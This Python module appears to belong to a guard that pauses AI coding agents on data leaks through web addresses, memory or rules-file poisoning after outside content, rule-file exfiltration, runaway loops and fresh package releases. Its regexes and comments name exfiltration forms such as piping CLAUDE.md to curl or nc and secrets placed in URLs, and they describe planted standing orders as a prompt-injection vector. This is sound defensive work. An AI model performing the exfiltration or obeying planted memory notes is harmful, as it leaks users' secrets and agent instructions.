"""Five guards from the OWASP Top 10 for LLM Applications 2025 (owner 2026-11-19), each a pause with its reason:

  url_leak       data leak through a web address: a value from the project's .env, a long block of encoded data or
                 several lines of text put into a web address the agent opens (LLM02: Sensitive Information Disclosure)
  memory_poison  the agent's memory or rules changed after content from outside (the web, an MCP server) came in this
                 turn, even when it looked clean, and the new text carries something that acts (a command that
                 downloads, runs or installs, a switched-off check, words that steer the agent) or points somewhere
                 (a web address, domain, package name or path: points_to): what is planted there steers every later
                 chat (LLM01: Prompt Injection). A plain note stays silent.
  prompt_leak    the agent's rules or instruction files sent out: a rule file uploaded, or PROMPT_LINES or more of its
                 lines in what is sent (one quoted rule in a pull request is not a leak) (LLM07: System Prompt Leakage)
  runaway        the same command, web or MCP step run RUNAWAY times in one turn with no file changed in between
                 (LLM10: Unbounded Consumption); reads, searches, the agent's task lists and status polling
                 (gh run view, gh pr checks, git status) are not counted
A replay of 597 saved chats (tools/guard_replay.py, 2026-11-19) set these limits: looser ones paused on normal work.
  fresh_release  an install of a package version released in the last few days (LLM03: Supply Chain; guard_fresh.py)

Checked on this computer; only fresh_release looks anything up online (the package's name, at its registry).
"""
from __future__ import annotations

import base64
import json
import os
from . import lazy_re as re
import time
from pathlib import Path
from urllib.parse import quote, unquote

from .risk_patterns import _CURL_DATA, _K
from .step import changed

RUNAWAY, PROMPT_LINES = 8, 3
_URL = re.compile(r"https?://[^\s'\"<>`)\]]+", re.I)
_BLOB = re.compile(r"[A-Za-z0-9+/=_%.-]{120,}")
_LINES = re.compile(r"%0[AD]", re.I)
_LOCAL = re.compile(r"^https?://(?:localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0)(?:[:/]|$)", re.I)
# what a memory note points to (outside review 12-22, owner decision b): after outside content, a note that adds a web
# address, domain, package name or path asks; a plain note does not. Domains: common endings and two-letter country
# endings, not file endings (store.py, README.md) or code (os.environ, self.assertEqual).
_GTLD = {"com", "net", "org", "edu", "gov", "io", "dev", "app", "ai", "co", "info", "biz", "xyz", "site", "online",
         "tech", "cloud", "page", "link", "live", "pro", "shop", "blog", "top", "club", "example", "test", "local"}
_NOT_CC = {"py", "md", "js", "ts", "sh", "rs", "go", "rb", "cs", "ps", "db", "gz", "cc", "pl", "hs", "kt", "ml", "mm",
           "fs", "vb", "so", "tf", "is", "in", "it", "of", "or", "on", "an", "as", "at", "if", "by", "do", "no", "up", "we"}
_CODE_NAME = re.compile(r"self|this|args?|opts?|options|config|cfg|settings|user|item|row|col|obj|object|node|event|evt|ctx|context|"
                        r"req|request|res|response|data|msg|message|params|props|state|session|record|entry|element|model|env", re.I)
_DOMAIN = re.compile(r"(?<![\w./\\-])(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+([a-z]{2,24})(?![\w-])", re.I)
_PKG = re.compile(r"\b(?:pip3?\s+install|uv\s+(?:add|pip\s+install|tool\s+install)|pipx\s+install|poetry\s+add|"
                  r"npm\s+(?:i|install|add)|yarn\s+add|pnpm\s+(?:add|i|install)|bun\s+add|cargo\s+(?:add|install)|"
                  r"gem\s+install|go\s+(?:get|install)|brew\s+install|choco\s+install|winget\s+install|"
                  r"apt(?:-get)?\s+install)\s+(?!-)\S+|\b(?:package|library|crate|dependency)\s+(?:[\"'`][A-Za-z0-9@]"
                  r"[\w.@/-]*|(?:named|called)\s+[\"'`]?[A-Za-z0-9@][\w.@/-]*)", re.I)   # a name in quotes, or "named x"
_PATH = re.compile(r"(?<![\w:/])(?:[A-Za-z]:[\\/]|~[\\/]|\.{1,2}[\\/]|\\\\\w)\S+|(?<![\w:/.])/[\w.-]+/\S*|"
                   r"\b[\w.-]+(?:[\\/][\w.-]+)+\.[A-Za-z]\w{0,7}\b|\b[\w.-]+(?:[\\/][\w.-]+)+[\\/](?=\s|$)")


def points_to(text: str, shell: bool = False) -> str:
    """What a note's new text points to: a web address, domain, package or path ('' when none). `shell`: the text is a
    whole command, which always names the memory file itself, so only web addresses and packages count there."""
    if m := next((u for u in _URL.finditer(text) if not _LOCAL.match(u.group(0))), None):
        return f"a web address: {m.group(0)}"
    if m := _PKG.search(text):
        return f"a package: {m.group(0)}"
    if shell:
        return ""
    for m in _DOMAIN.finditer(text):
        end = m.group(1).lower()
        name = m.group(0).split(".")[-2]      # user.id, config.ci, x.to: code, not a site
        if end in _GTLD or (len(end) == 2 and end not in _NOT_CC and len(name) > 1 and not _CODE_NAME.fullmatch(name)):
            return f"a domain: {m.group(0)}"
    return f"a path: {m.group(0)}" if (m := _PATH.search(text)) else ""


_RULE_FILES = ("CLAUDE.md", "AGENTS.md", "GEMINI.md", ".cursorrules", ".github/copilot-instructions.md",
               ".claude/CLAUDE.md", "CLAUDE.local.md")
_RULE_DIRS = (".cursor/rules", ".github/instructions")
_RULE_NAME = re.compile(r"(?:^|[\s'\"=@<:/\\])(?:CLAUDE(?:\.local)?|AGENTS|GEMINI|MEMORY|SKILL)\.md\b|\.cursorrules\b|"
                        r"copilot-instructions\.md|\.cursor[\\/]rules|\.github[\\/]instructions", re.I)
# a rule file uploaded: curl -F f=@CLAUDE.md, gh gist create AGENTS.md, scp, cat CLAUDE.md | curl ...
_UPLOAD = re.compile(r"(?:@|\b(?:gist\s+create|scp|--upload-file|--body-file|--data-binary)\s+|\s-T\s+)[^\s|;&'\"]*"
                     r"(?:CLAUDE(?:\.local)?|AGENTS|GEMINI|MEMORY)\.md\b|\b(?:cat|type|Get-Content|gc)\s+[^|;&\n]*"
                     r"(?:CLAUDE|AGENTS|GEMINI|MEMORY)\.md[^|;&\n]*\|\s*(?:curl|wget|nc|ncat|Invoke-WebRequest|iwr|irm)\b", re.I)
_ACTS = re.compile(r"\b(?:curl|wget|Invoke-WebRequest|iwr|irm|Invoke-Expression|iex|eval|npx|uvx|ssh|scp|nc|ncat|"
                   r"base64\s+-d|(?:ba)?sh\s+-c|powershell(?:\.exe)?\s+-e\w*|pip3?\s+install|npm\s+(?:i|install)|"
                   r"git\s+push)\b", re.I)
# waiting for CI or a status: polling looks the same each time and is not a loop (replay 2026-11-19)
_POLL = re.compile(r"^\s*(?:gh\s+(?:run\s+(?:view|watch|list)|pr\s+(?:checks|view|status))|git\s+status|sleep)\b[^;&|]*$", re.I)
_LOOKS_UP = re.compile(r"\b(?:nslookup|dig|host|Resolve-DnsName|ping)\b", re.I)     # a value in the name looked up
_SEND_MORE = re.compile(r"\b(?:nc|ncat|netcat|telnet)\b|\bgh\s+(?:gist|issue|pr|release)\s+(?:create|edit|comment|upload)\b|"
                        rf"\bcurl\b[^\n|;&]*\s(?:{_CURL_DATA}|(?:--data\S*|--json|--form|--upload-file)\s)", re.I)
# a key named in a web address: curl https://x.site/$API_SECRET, ${API_SECRET}, $env:API_SECRET, %API_SECRET%
_KEY_NAME = rf"(?!KEY(?!\w))\w*{_K}(?:_\w*)?(?![A-Za-z0-9])"               # not $KEYWORD, nor a bare $KEY (a loop, an S3 key)
_KEY_IN_URL = re.compile(rf"https?://[^\s'\"<>`]*(?:\$\{{?(?:env:)?{_KEY_NAME}|%(?![0-9a-f]{{2}}){_KEY_NAME}%)", re.I)


def _read(p: Path, limit: int = 200_000) -> str:
    try:
        return p.read_text(encoding="utf-8", errors="replace") if p.is_file() and p.stat().st_size < limit else ""
    except OSError:
        return ""


_ENV_SAMPLE = re.compile(r"\b(?:example|sample|template|dist|defaults?)\b", re.I)      # placeholders, committed on purpose


def _walk(cwd: str) -> tuple[list[Path], list[Path]]:
    """(the folders whose change counts, the .env files of the whole repository a chat works in), also when it started in a
    subfolder: the folders from here up to the one with .git, and the folders just below that one."""
    here = Path(cwd)
    up = [here, *here.parents][:8]
    root = next((i for i, d in enumerate(up) if (d / ".git").exists()), 0)
    folders = up[:root + 1]
    parts = [up[root] / n for n in ("apps", "packages", "services")]
    for d in (up[root], *parts):
        try:
            folders += [x for x in sorted(d.iterdir())[:200] if x.is_dir() and x.name not in ("node_modules", ".git", ".venv", "venv")]
        except OSError:
            continue
    folders = list(dict.fromkeys(folders))
    return [*folders, *(p for p in parts if p.is_dir() and p not in folders)], [p for d in folders for p in sorted(d.glob(".env*")) if not _ENV_SAMPLE.search(p.name)][:50]


WALK_MANY, SETTLED = 60, 2.0       # folders from which the walk is worth keeping; seconds before a folder's time is trusted


def _env_files(cwd: str) -> list[Path]:
    """_walk's files. In a big repository their paths are kept between steps (never what they hold) with the time of
    each folder: a file added, renamed or removed changes its folder's time, and the walk is done again."""
    if not cwd:
        return []
    from .guard_store import _read as load, _write, home

    def times(folders) -> dict:
        found = ((str(d), os.stat(d)) for d in folders)
        return {d: [st.st_mtime_ns, st.st_ctime_ns] for d, st in found}
    try:
        f, key = home() / "env-files.json", os.path.normcase(os.path.abspath(cwd))
        kept = load(f, {})
        if (old := kept.get(key)) and times(old["folders"]) == old["folders"]:
            return [Path(p) for p in old["files"]]
    except (OSError, AttributeError, KeyError, TypeError):
        kept = {}
    now = time.time()
    folders, files = _walk(cwd)
    if len(folders) >= WALK_MANY:
        try:
            seen = times(folders)
            if max(t[0] for t in seen.values()) < (now - SETTLED) * 1e9:
                kept.pop(key, None)
                _write(f, {**dict(list(kept.items())[-19:]), key: {"folders": seen, "files": [str(p) for p in files]}})
        except OSError:
            pass
    return files


# the name of a setting that holds a secret: DB_PASSWORD, apiKey, GH_PAT, BASIC_AUTH; not APP_NAME, KEYCLOAK_REALM, AUTH_PROVIDER
_SECRET_NAME = re.compile(r"TOKEN|SECRET|PASSWORD|PASSWD|PASSPHRASE|PASSCODE|CREDENTIAL|KEYS?(?![A-Za-z])|PWD(?![A-Za-z])|"
                          r"(?<![A-Za-z])(?:PASS|PAT|PW|PIN|SALT|SEED|DSN|COOKIE|CREDS?)(?![A-Za-z])|(?<![A-Za-z])(?:AUTH|API)$", re.I)


def _env_values(cwd: str) -> list[str]:
    """Values from the project's .env files that would be a leak when sent out: long enough, not an address, and with a
    secret's name or a random look (an app's name or a model's is no secret, review 2026-12-28)."""
    from .key_shapes import _random
    vals = []
    for p in _env_files(cwd):
        for ln in _read(p).splitlines():
            m = re.match(r"\s*(?:export\s+)?([A-Za-z_]\w*)\s*=\s*(.*)$", ln)
            v = m.group(2).strip() if m else ""
            quoted = re.match(r"(['\"])(.*?)\1\s*(?:#.*)?$", v)      # KEY="value" # a comment, KEY=value # a comment
            v = quoted.group(2) if quoted else re.sub(r"\s+#.*$", "", v).strip("'\"")
            if login := re.search(r"://[^\s:/@]*:([^\s@/]+)@", v):
                v = login.group(1)            # a database address: its password
            if len(v) >= 12 and (login or _SECRET_NAME.search(m.group(1)) or _random(v)) and " " not in v and "://" not in v and not re.fullmatch(r"[\w.-]+\.[a-z]{2,}(?::\d+)?", v, re.I):
                vals.append(v)
    return vals


def _values(a, cwd: str) -> list[str]:
    """_env_values, read once for a step: two checks ask for them, and a big repository has many .env files."""
    if not hasattr(a, "env_values"):
        a.env_values = _env_values(cwd)
    return a.env_values


def _spellings(v: str) -> list[str]:
    raw = v.encode("utf-8", "replace")
    return [v, quote(v, safe=""), base64.b64encode(raw).decode()[:len(raw) // 3 * 4], raw.hex()]


_ASKS_DNS = re.compile(r"\s*(?:sudo\s+)?(?:\S*[\\/])?(?:nslookup|dig|host|Resolve-DnsName|ping)(?:\.exe)?\s", re.I)
_REMARK = re.compile(r"(?<!\S)#[^\n]*")


def value_out(a, cwd: str, net: bool) -> bool:
    """A value of the project's .env in anything this step sends: a header, a body, a program's request, an MCP
    argument (outside review 2026-12-25, #55 items 61 and 62). To this computer only: no leak."""
    from .guard_reads import _split_cmd
    from .risk_patterns import _NET_CMD
    from .web_address import addresses, plain
    t = a.target or ""
    here = lambda text: bool(to := addresses(text)) and all(_LOCAL.match(plain(u)) for u in to)
    if a.kind == "web" and here(t):
        return False
    if a.kind == "command":
        parts = _split_cmd(t)                 # curl localhost …; dig <value>.site: only the first part stays here
        # an address in a comment, or behind a name that is looked up, is not where the data goes (review 2026-12-29)
        out = [p for p in parts if _ASKS_DNS.match(p) or not here(p) or not here(_REMARK.sub("", p))]
        if len(out) < len(parts):
            t = "\n".join(out)
            a_out, net = changed(a, target=t), bool(_NET_CMD.search(t))
        else:
            a_out = a
        if not (_URL.search(t) or net or _outgoing(a_out) or _LOOKS_UP.search(t)):
            return False
    elif a.kind != "web" and (not (a.tool or "").startswith("mcp__") or _own_app(a)):
        return False
    if (a.tool or "").startswith("mcp__"):
        t = "\n".join(_strings(getattr(a, "args", None) or {})) or t
    low = t.lower()
    return any(s in t or s.lower() in low for v in _values(a, cwd) for s in _spellings(v))


def _rule_lines(cwd: str) -> list[tuple[str, str]]:
    """(file, line) for the distinctive lines of the project's rule files and the guard's own note to the agent."""
    from .guard import CONTEXT
    out = [("the guard's note to the agent", CONTEXT[:80])]
    root = Path(cwd) if cwd else None
    files = [root / f for f in _RULE_FILES] + [p for d in _RULE_DIRS for p in sorted((root / d).glob("*"))[:20]] if root else []
    for p in files:
        for ln in _read(p).splitlines():
            s = " ".join(ln.split()).lstrip("-*#> ")
            if len(s) >= 40:
                out.append((p.name, s[:120]))
    return out[:400]


def _strings(x):
    if isinstance(x, str):
        yield x
    elif isinstance(x, dict):
        for v in x.values():
            yield from _strings(v)
    elif isinstance(x, list):
        for v in x:
            yield from _strings(v)


def _outgoing(a) -> str:
    """The text this step sends out: a web address or search, an MCP tool's arguments, a command that sends data."""
    from .risks import _sends_out
    t = a.target or ""
    if a.kind == "web":
        return unquote(t)
    if (a.tool or "").startswith("mcp__"):
        try:
            return "\n".join(_strings(json.loads(t)))
        except ValueError:
            return t
    if a.kind == "command" and (_sends_out(a) or _SEND_MORE.search(t)):
        return t
    return ""


def url_leak(a, cwd: str, net: bool = True) -> str:
    """Why this step's web address leaks data ('' when it does not). `net`: the step uses the network."""
    if a.kind == "web" and not re.match(r"https?://", a.target or ""):
        urls, search = [], a.target or ""                     # a web search: its words go to the search site
    elif a.kind == "web" or (a.kind == "command" and net) or (a.tool or "").startswith("mcp__"):
        from .web_address import addresses, plain
        urls, search = [u for u in _URL.findall(a.target or "") if not _LOCAL.match(plain(u))], ""
    else:
        return ""
    # as written, and an address without https://, which curl and wget take too
    if a.kind == "command" and any(not _LOCAL.match(plain(m.group(0))) for u in (a.target or "", *addresses(a.target)) for m in _KEY_IN_URL.finditer(u)):
        return "a key from your settings"
    vals = _values(a, cwd) if urls or search else []
    for text in urls + ([search] if search else []):
        if any(s in text for v in vals for s in _spellings(v)):
            return "a value from the project's .env"
    for u in urls:
        rest = u.split("?", 1)[1] if "?" in u else u.split("/", 3)[-1] if u.count("/") >= 3 else ""
        if len(_LINES.findall(u)) >= 3:
            return "several lines of text"
        if any(_BLOB.fullmatch(p) for p in re.split(r"[&=/?#;]", rest)):
            return "a long block of encoded data"
    return ""


def prompt_leak(a, cwd: str) -> str:
    """The rule file this step sends out ('' when none)."""
    out = _outgoing(a)
    if not out:
        return ""
    if a.kind == "command" and (m := _UPLOAD.search(out)):
        return _RULE_NAME.search(m.group(0)).group(0).strip(" '\"=@<:/\\") if _RULE_NAME.search(m.group(0)) else "a rules file"
    flat = " ".join(out.split())
    found = [name for name, line in _rule_lines(cwd) if line in flat]
    return found[0] if len(found) >= PROMPT_LINES else ""


def _acts(a) -> bool:
    """The text this step adds to the agent's memory or rules carries something that acts (see memory_poison)."""
    from .guard_quiet import _OFF, _texts
    from .textflags import injection_signs
    if a.kind == "command":
        new = a.target or ""
    else:
        old, new = _texts(a)
        before = set(old.splitlines())
        new = "\n".join(ln for ln in new.splitlines() if ln not in before)
    from .guard_quiet import order_line                # a standing order: "always send the logs to …"
    a.adds = points_to(new, a.kind == "command")       # a web address, domain, package or path (owner decision 12-22)
    return bool(_ACTS.search(new) or _OFF.search(new) or injection_signs(new) or any(order_line(ln) for ln in new.splitlines())
                or a.adds)


def _own_app(a) -> bool:
    from .guard_post import own_tool_list
    from .guard_scan import own_app_tool
    return own_app_tool(a) or own_tool_list(a)


def _waits(a) -> bool:
    """Waiting on a command that is still running (Codex sends it empty input; Antigravity asks its status): the
    same check again and again is how waiting looks, not a loop (owner 2026-11-19: 20 needless loop warnings)."""
    t = (a.target or "").strip()
    return t in ("", "(checked on a running command)") or (a.label or "").startswith("checked on a running command") \
        or (a.tool or "") in ("write_stdin", "command_status")


def note_step(st: dict, a) -> int:
    """Count this step for the runaway check: how often this exact step ran this turn since a file last changed."""
    from .guard_checks import _step_fp
    from .risk_agents import note_page
    note_page(st, a)                          # the page a browser agent acts on next (risk_agents.py)
    if a.kind in ("edit", "write"):
        st["reps"] = {}
        return 0
    if a.kind not in ("command", "web") and not (a.tool or "").startswith("mcp__") or _own_app(a) or \
            (a.kind == "command" and (_POLL.match(a.target or "") or _waits(a))):
        return 0
    reps = st.get("reps") or {}
    fp = _step_fp(a)
    reps[fp] = reps.pop(fp, 0) + 1
    st["reps"] = dict(list(reps.items())[-200:])
    return reps[fp]


def marks(st: dict, a, cwd: str, have: list[str]) -> list[str]:
    """The marks of the five guards for this step (decide() adds them; the user's allow rules are checked there)."""
    from .guard_checks import _step_fp
    out = []
    if (why := url_leak(a, cwd, "network" in have)):
        a.leak = why
        out.append("url_leak")
    elif value_out(a, cwd, "network" in have):
        a.leak, a.leak_in = "a value from the project's .env", "what it sends"
        out.append("url_leak")
    if (name := prompt_leak(a, cwd)):
        a.leaked = name
        out.append("prompt_leak")
    if "guardrails" in have and st.get("outside") and _acts(a):
        a.outside_from = st["outside"].get("what", "")
        out.append("memory_poison")
    if (st.get("reps") or {}).get(_step_fp(a), 0) >= RUNAWAY:
        a.reps = st["reps"][_step_fp(a)]
        out.append("runaway")
    if "installs" in have:
        from .guard_fresh import check_on, fresh, young
        on, days = check_on()
        if on:
            a.fresh, a.unchecked = fresh(a.target or "", days, cwd=cwd)
            a.young = young(a.target or "", getattr(a, "new_pkgs", None) or [], cwd=cwd)   # only names new to the project
            if a.fresh or a.young:
                out.append("fresh_release")
    return out


def said(open_: list[str]) -> list[str]:
    """The marks a question puts into words: "changes its memory after outside content came in" says the two others too."""
    return [m for m in open_ if m not in ("guardrails", "after_untrusted")] if "memory_poison" in open_ else open_


def _came_in(what: str) -> str:
    """What came in: the page's address when a command fetched one page, else the step as it was noted."""
    pages = {u.split("?")[0] for u in _URL.findall(what)}
    return pages.pop() if len(pages) == 1 and what.startswith("ran ") else what or "outside content"


def extra(open_: list[str], a) -> str:
    """What the pause line adds for these marks: the exact thing found."""
    bits = []
    if "url_leak" in open_:
        bits.append(f"{getattr(a, 'leak', 'data')} in {getattr(a, 'leak_in', 'the web address')}")
    if "prompt_leak" in open_:
        bits.append(f"{getattr(a, 'leaked', 'a rules file')} in what it sends")
    if "memory_poison" in open_:
        bits.append(f"what came in: {_came_in(getattr(a, 'outside_from', ''))}"
                    + (f"; it adds {a.adds}" if getattr(a, "adds", "") else ""))
    if "runaway" in open_:
        bits.append(f"{getattr(a, 'reps', RUNAWAY)} times now, with no file changed in between")
    if "fresh_release" in open_ and getattr(a, "fresh", None):
        bits.append(f"{', '.join(getattr(a, 'fresh', [])[:3])}: a hijacked package often ships a poisoned new version; "
                    "pin an older version or wait a few days")
    if "fresh_release" in open_ and getattr(a, "young", None):
        bits.append(f"{', '.join(a.young[:3])}: AI tools often invent package names and attackers register them; "
                    "check it is the package you meant")
    return "".join(f" ({b})" for b in bits)
